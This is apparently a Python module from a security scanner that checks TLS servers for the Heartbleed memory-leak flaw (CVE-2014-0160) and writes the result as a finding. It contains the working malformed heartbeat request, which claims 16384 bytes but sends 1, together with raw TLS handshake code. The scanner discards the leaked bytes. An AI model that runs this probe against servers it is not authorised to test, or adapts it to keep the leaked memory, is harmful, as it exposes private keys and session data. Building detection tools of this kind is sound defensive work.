"""[SAFETY: active-probe] tls-heartbeat-overread: early, NON-DESTRUCTIVE
detection of a Heartbleed-class memory leak (CVE-2014-0160).

Principle (the answer to "is there a way other than a destructive one?"):
yes, a protocol overread. A vulnerable server answers a heartbeat request
with a payload FAR longer than requested = process memory is read along
with it. Detection takes one probe, no crash, no state change.

Evidence discipline (important):
  - ONLY the fact "overread N bytes" is recorded: the leaked memory CONTENT
    is NOT kept, NOT printed, and does not go into findings (zero data
    retention for leaked content);
  - one probe per run; no retries;
  - not an extraction tool: it stops at the verdict.

Covered class: TLS heartbeat overread (TLS 1.0-1.2 + the OpenSSL heartbeat
extension; TLS 1.3 does not use heartbeat). The memory-corruption class
(overflow/UAF) is indeed NOT covered here: its detection is crash-based
(fuzzing) = disruptive, and stays on HOLD per the catalogue.
"""
from __future__ import annotations

import argparse
import json
import socket
import struct
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402
from ua import user_agent  # noqa: E402

TLS_CONTENT_HANDSHAKE = 22
TLS_CONTENT_ALERT = 21
TLS_CONTENT_HEARTBEAT = 24
HS_SERVER_HELLO_DONE = 14
MAX_HANDSHAKE_BYTES = 32_768


def build_client_hello(host: str) -> bytes:
    """TLS 1.2 ClientHello + heartbeat extension + SNI (handshake only:
    no key exchange; reaching ServerHelloDone is enough for the probe)."""
    sni = host.encode("ascii")
    sni_list = b"\x00" + struct.pack(">H", len(sni)) + sni
    sni_data = struct.pack(">H", len(sni_list)) + sni_list
    sni_ext = b"\x00\x00" + struct.pack(">H", len(sni_data)) + sni_data
    hb_ext = b"\x00\x0f" + struct.pack(">H", 1) + b"\x01"
    ext = sni_ext + hb_ext
    # modern ECDHE + legacy RSA (the server chooses; we stop at
    # ServerHelloDone: the key exchange is not needed for the probe)
    ciphers = struct.pack(">H", 16) + bytes.fromhex(
        "c02fc030c013c014002f0035c009c00a")
    body = (b"\x03\x03"                       # client version TLS 1.2
            + bytes(range(32))                # random (deterministic for tests)
            + b"\x00"                         # session id len
            + ciphers
            + b"\x01\x00"                     # compression: null
            + struct.pack(">H", len(ext)) + ext)
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs


def build_heartbeat_request() -> bytes:
    """Heartbeat request: claims 16384 bytes, sends 1 byte. Exactly one
    probe: do not repeat it against the same target within a run."""
    msg = b"\x01" + struct.pack(">H", 16384) + b"A"
    return b"\x18\x03\x03" + struct.pack(">H", len(msg)) + msg


def _recv_exact(sock: socket.socket, n: int, buf: bytearray) -> bytes | None:
    while len(buf) < n:
        chunk = sock.recv(min(4096, n - len(buf)))
        if not chunk:
            return None
        buf.extend(chunk)
    out = bytes(buf[:n])
    del buf[:n]
    return out


def read_tls_record(sock: socket.socket, buf: bytearray) -> tuple[int, bytes] | None:
    hdr = _recv_exact(sock, 5, buf)
    if hdr is None:
        return None
    rtype = hdr[0]
    (ln,) = struct.unpack(">H", hdr[3:5])
    if ln == 0 or ln > 18_000:
        return None
    payload = _recv_exact(sock, ln, buf)
    if payload is None:
        return None
    return rtype, payload


def handshake_until_done(sock: socket.socket, host: str) -> bool:
    """Send the ClientHello, read records until ServerHelloDone. Returns
    False when the connection/protocol fails (fail-closed)."""
    buf = bytearray()
    sock.sendall(build_client_hello(host))
    total = 0
    while total < MAX_HANDSHAKE_BYTES:
        rec = read_tls_record(sock, buf)
        if rec is None:
            return False
        rtype, payload = rec
        total += len(payload)
        if rtype == TLS_CONTENT_ALERT:
            return False
        if rtype == TLS_CONTENT_HANDSHAKE and payload:
            if payload[0] == HS_SERVER_HELLO_DONE:
                return True
    return False


def probe_heartbeat(sock: socket.socket) -> dict:
    """One heartbeat request. An overread is detected when the response
    payload is > the 1 byte that was sent. The payload content is NOT kept."""
    buf = bytearray()
    sock.sendall(build_heartbeat_request())
    sock.settimeout(5.0)
    while True:
        rec = read_tls_record(sock, buf)
        if rec is None:
            return {"vulnerable": False, "overread_len": 0,
                    "detail": "no heartbeat response (not vulnerable "
                              "or not supported)"}
        rtype, payload = rec
        if rtype == TLS_CONTENT_HEARTBEAT and len(payload) >= 3:
            actual = len(payload) - 3  # type(1) + length(2)
            # detection rule: we send 1 byte; a vulnerable server
            # answers with FAR more (reading process memory)
            if actual > 1:
                overread = actual - 1
                # zero data retention: the payload is dropped, only its size is kept
                return {"vulnerable": True, "overread_len": overread,
                        "detail": f"claimed 1 byte, the server answered "
                                  f"{actual} bytes: process memory "
                                  "is read along (NOT kept in the "
                                  "evidence)"}
            return {"vulnerable": False, "overread_len": 0,
                    "detail": f"payload {actual} bytes = as requested "
                              "(not vulnerable)"}
        if rtype == TLS_CONTENT_ALERT:
            return {"vulnerable": False, "overread_len": 0,
                    "detail": "alert from the server (not vulnerable)"}


def check(url: str, timeout: float = 10.0, port: int = 443) -> dict:
    host = urllib.parse.urlparse(
        url if "://" in url else f"https://{url}").hostname
    if not host:
        return {"error": "invalid host", "requests": 0}
    try:
        with socket.create_connection((host, port), timeout=timeout) as sock:
            sock.settimeout(timeout)
            if not handshake_until_done(sock, host):
                return {"error": "handshake did not complete (not TLS 1.2 "
                                 "heartbeat-capable / blocked): no "
                                 "claim", "requests": 1}
            res = probe_heartbeat(sock)
            res.update(port=port, requests=1)
            return res
    except (OSError, ValueError) as exc:
        return {"error": f"{type(exc).__name__}: {exc}", "requests": 1}


def audit(url: str, result: dict) -> tuple[list[dict], dict]:
    if result.get("error"):
        rows = [make_finding(
            tool="tls-heartbeat-overread",
            title=f"Heartbeat overread check on {url}: cannot be judged",
            severity="info",
            description=(f"{result['error']}: detection not run "
                         "(no claim, fail-closed)."),
            target_url=url,
            evidence_kind="request-response", finding_class="posture",
            confidence=1.0, status="unconfirmed", verdict=1,
            extra={"category": "MISC", "safety_class": "active-probe"})]
        return rows, {"url": url, "error": True}
    if result.get("vulnerable"):
        rows = [make_finding(
            tool="tls-heartbeat-overread",
            title=f"TLS heartbeat overread on {url} "
                  f"port {result.get('port', 443)} "
                  f"(+{result['overread_len']} byte) [CVE-2014-0160]",
            severity="high",
            description=f"The heartbeat request sent 1 byte but "
                        f"got {1 + result['overread_len']} bytes back: server process "
                        "memory is read along (the Heartbleed class, "
                        "CVE-2014-0160, CWE-125: OpenSSL 1.0.1-1.0.1f, "
                        "patched since April 2014). NON-DESTRUCTIVE detection, "
                        "one probe; the leaked memory content is NOT kept "
                        "in the evidence (zero data retention). 2026 context: "
                        "this finding is now most valid on "
                        "legacy/IoT/embedded devices and internal servers that "
                        "were never updated, not on modern stacks.",
            recommendation="Update OpenSSL to >=1.0.1g (released April "
                           "2014) or the latest supported version, rotate "
                           "keys + certificates, invalidate every session. "
                           "Reference: nvd.nist.gov/vuln/detail/"
                           "CVE-2014-0160.",
            cwe="CWE-125",
            target_url=url,
            response=f"overread {result['overread_len']} bytes "
                     f"(content not kept)",
            evidence_kind="request-response", finding_class="weakness",
            confidence=1.0, status="confirmed", verdict=3,
            extra={"category": "MEMORY-DISCLOSURE",
                   "safety_class": "active-probe",
                   "overread_len": result["overread_len"],
                   "leaked_content_retained": False,
                   "cve": "CVE-2014-0160",
                   "port": result.get("port", 443)})]
        return rows, {"url": url, "vulnerable": True,
                      "overread_len": result["overread_len"]}
    rows = [make_finding(
        tool="tls-heartbeat-overread",
        title=f"No heartbeat overread on {url}",
        severity="info",
        description=f"Heartbeat probe finished: {result.get('detail')} "
                    "(CLEAR/inventory).",
        target_url=url,
        response=result.get("detail", "")[:200],
        evidence_kind="request-response", finding_class="posture",
        confidence=1.0, status="confirmed", verdict=0,
        extra={"category": "CLEAR", "safety_class": "active-probe"})]
    return rows, {"url": url, "vulnerable": False}


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", required=True, help="https://host[:port]")
    ap.add_argument("--port", type=int, default=443,
                    help="TLS service port (refined: 8443/993/465/995: "
                         "legacy/IoT devices often use non-443 ports)")
    ap.add_argument("--out", default="heartbeat_findings.json")
    args = ap.parse_args()
    _ = user_agent()  # UA guard consistency across skills
    result = check(args.url, port=args.port)
    rows, meta = audit(args.url, result)
    write_findings(args.out, rows,
                   {**meta, "requests": result["requests"],
                    "safety_class": "active-probe"})
    print(f"tls-heartbeat-overread: vulnerable={meta.get('vulnerable')} "
          f"-> {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
